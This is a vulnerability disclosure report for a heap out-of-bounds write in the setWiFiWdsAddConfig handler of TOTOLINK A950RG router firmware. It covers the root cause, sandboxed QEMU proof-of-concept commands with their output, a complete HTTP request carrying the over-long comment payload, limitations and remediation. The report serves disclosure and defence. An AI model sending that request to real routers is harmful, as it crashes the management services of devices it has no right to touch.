# Report 08 — setWiFiWdsAddConfig comment Heap Memory Corruption (A950RG)

| Field | Details |
|---|---|
| Vendor | TOTOLINK |
| Product | A950RG |
| Firmware | V4.1.2cu.5268_B20221104 |
| SHA-256 | `fcf25f006f30575abb7356f0dd4325c4c952bd77f76b98166fbeb0de6c3d2c4f` |
| Binary | `/lib/cste_modules/wireless.so` |
| Function | `wireless.so:setWiFiWdsAddConfig` |
| CWE | CWE-787 |
| Auth required | Yes — valid web session |
| CVSS 3.1 | 4.9 — AV:N/AC:L/PR:H/UI:N/S:U/C:N/I:N/A:H (MEDIUM) |
| Firmware download | https://www.totolink.tw/support_view/A950RG |

## Summary

`wireless.so:setWiFiWdsAddConfig` reads the request field `comment` and, when it is longer than 19 bytes, writes two NUL bytes at the fixed offsets `comment[40]` and `comment[41]` before copying it into a 22-byte stack local. Because `comment` points into the heap-allocated cJSON request tree, these writes land in the next parsed JSON item. With a 20-byte comment followed by a nested JSON object, the write corrupts that object's `child` pointer and the vendor `cJSON_Delete` crashes when the request is freed. An authenticated attacker can therefore corrupt heap memory and crash the management service.

## Root Cause

### Vulnerability — fixed-offset write past the `comment` string

```
POST /cgi-bin/cstecgi.cgi  {"topicurl":"setting/setWiFiWdsAddConfig", ..., "comment":"<20 bytes>", "<nested>":{...}}
  -> comment (attacker-controlled, heap string inside the cJSON tree)
  -> wireless.so:setWiFiWdsAddConfig (Ghidra 0x16b44)
  -> strlen(comment) > 19 -> comment[40] = comment[41] = 0   <- out-of-bounds heap write
  -> strcpy(sp+0x4e [22 bytes], comment)
  -> next cJSON item's child pointer corrupted (0x55572780 -> 0x55570000)
  -> cJSON_Delete() dereferences it -> SIGSEGV
```

- The write offsets do not depend on the actual string length, so any comment longer than 19 bytes writes outside the string buffer.
- `setting/setWiFiWdsAddConfig` is session-gated; the web UI (`web_cste/wireless/wds.asp`) sends a session token.

## PoC

### Environment

- Vendor firmware rootfs executed under QEMU user-mode in a disposable, rootless sandbox.
- The vulnerable handler is invoked directly from the exact vendor module, with request and AP-MIB APIs backed by test fixtures.
- Loopback-only / private network namespace; no physical or internet-facing router was contacted.

The harness parses a request-shaped JSON body with the vendor cJSON library, calls the vendor handler and frees the tree with the vendor `cJSON_Delete`.

### Step 1 — Control: 19-byte comment + nested object

```sh
python3 poc/repro_wds_heap_oob_qemu.py 19 nested 12
```

`cJSON_Delete` returns normally.

### Step 2 — Control: no long comment

```sh
python3 poc/repro_wds_heap_oob_qemu.py 0 0 12
```

`cJSON_Delete` returns normally.

### Step 3 — Corruption: 20-byte comment + nested object

```sh
python3 poc/repro_wds_heap_oob_qemu.py 20 nested 12
```

```
extra.child: 0x55572780 -> 0x55570000
handler returns; cJSON_Delete -> SIGSEGV
```

### Request shape

```http
POST /cgi-bin/cstecgi.cgi HTTP/1.1
Host: <router-ip>
Content-Type: application/json
Cookie: SESSION_ID=<valid-session>

{"topicurl":"setting/setWiFiWdsAddConfig","token":"<valid-session>","wifiIdx":"0","addEffect":"1","wdsList":"001122334455","comment":"AAAAAAAAAAAAAAAAAAAA","extra":{"k":"v"}}
```

### Oracle scripts

| File | Purpose |
|---|---|
| `poc/repro_wds_heap_oob_qemu.py` | Exact-module + exact-cJSON harness (modes above) |
| `poc/a950rg_wdsheap_harness.c`, `poc/a950rg_wdsheap_fixture.c` | Harness and fixture sources |

## Impact

- Out-of-bounds heap write controlled by request content; corruption of parser structures.
- Denial of service: the management service crashes when the request is freed.

**Preconditions:** valid web session; access to the management interface.

## Validation

| Item | Status |
|---|---|
| Environment | QEMU user-mode, isolated sandbox (exact vendor module) |
| Reproduction level | Handler-level (direct invocation of the vulnerable function) |
| Full HTTP path | Not demonstrated |
| Network isolation | Loopback-only / private namespace |
| Controls | 19-byte comment and no-comment requests free normally |
| Data | Synthetic only |
| Physical device tested | No |
| Evidence artifacts | `poc/repro_wds_heap_oob_qemu.py` |

## Limitations

- Reproduced at handler level; the request was not delivered end-to-end through lighttpd, the CGI dispatcher and the backend service, so it was not shown that the real backend preserves the JSON field order and frees the same tree.
- Code execution was not demonstrated; the demonstrated impact is a crash.
- Behaviour on a physical device was not verified.

## Remediation

1. Remove the fixed-offset writes; truncate inside a correctly sized local copy (e.g. `snprintf(local, sizeof(local), "%s", comment)`).
2. Enforce the comment length limit on the server side and reject longer values.
3. Restrict the management interface to trusted networks.

## Credit

- Please credit: doanmanhducz (Dokja Doan)
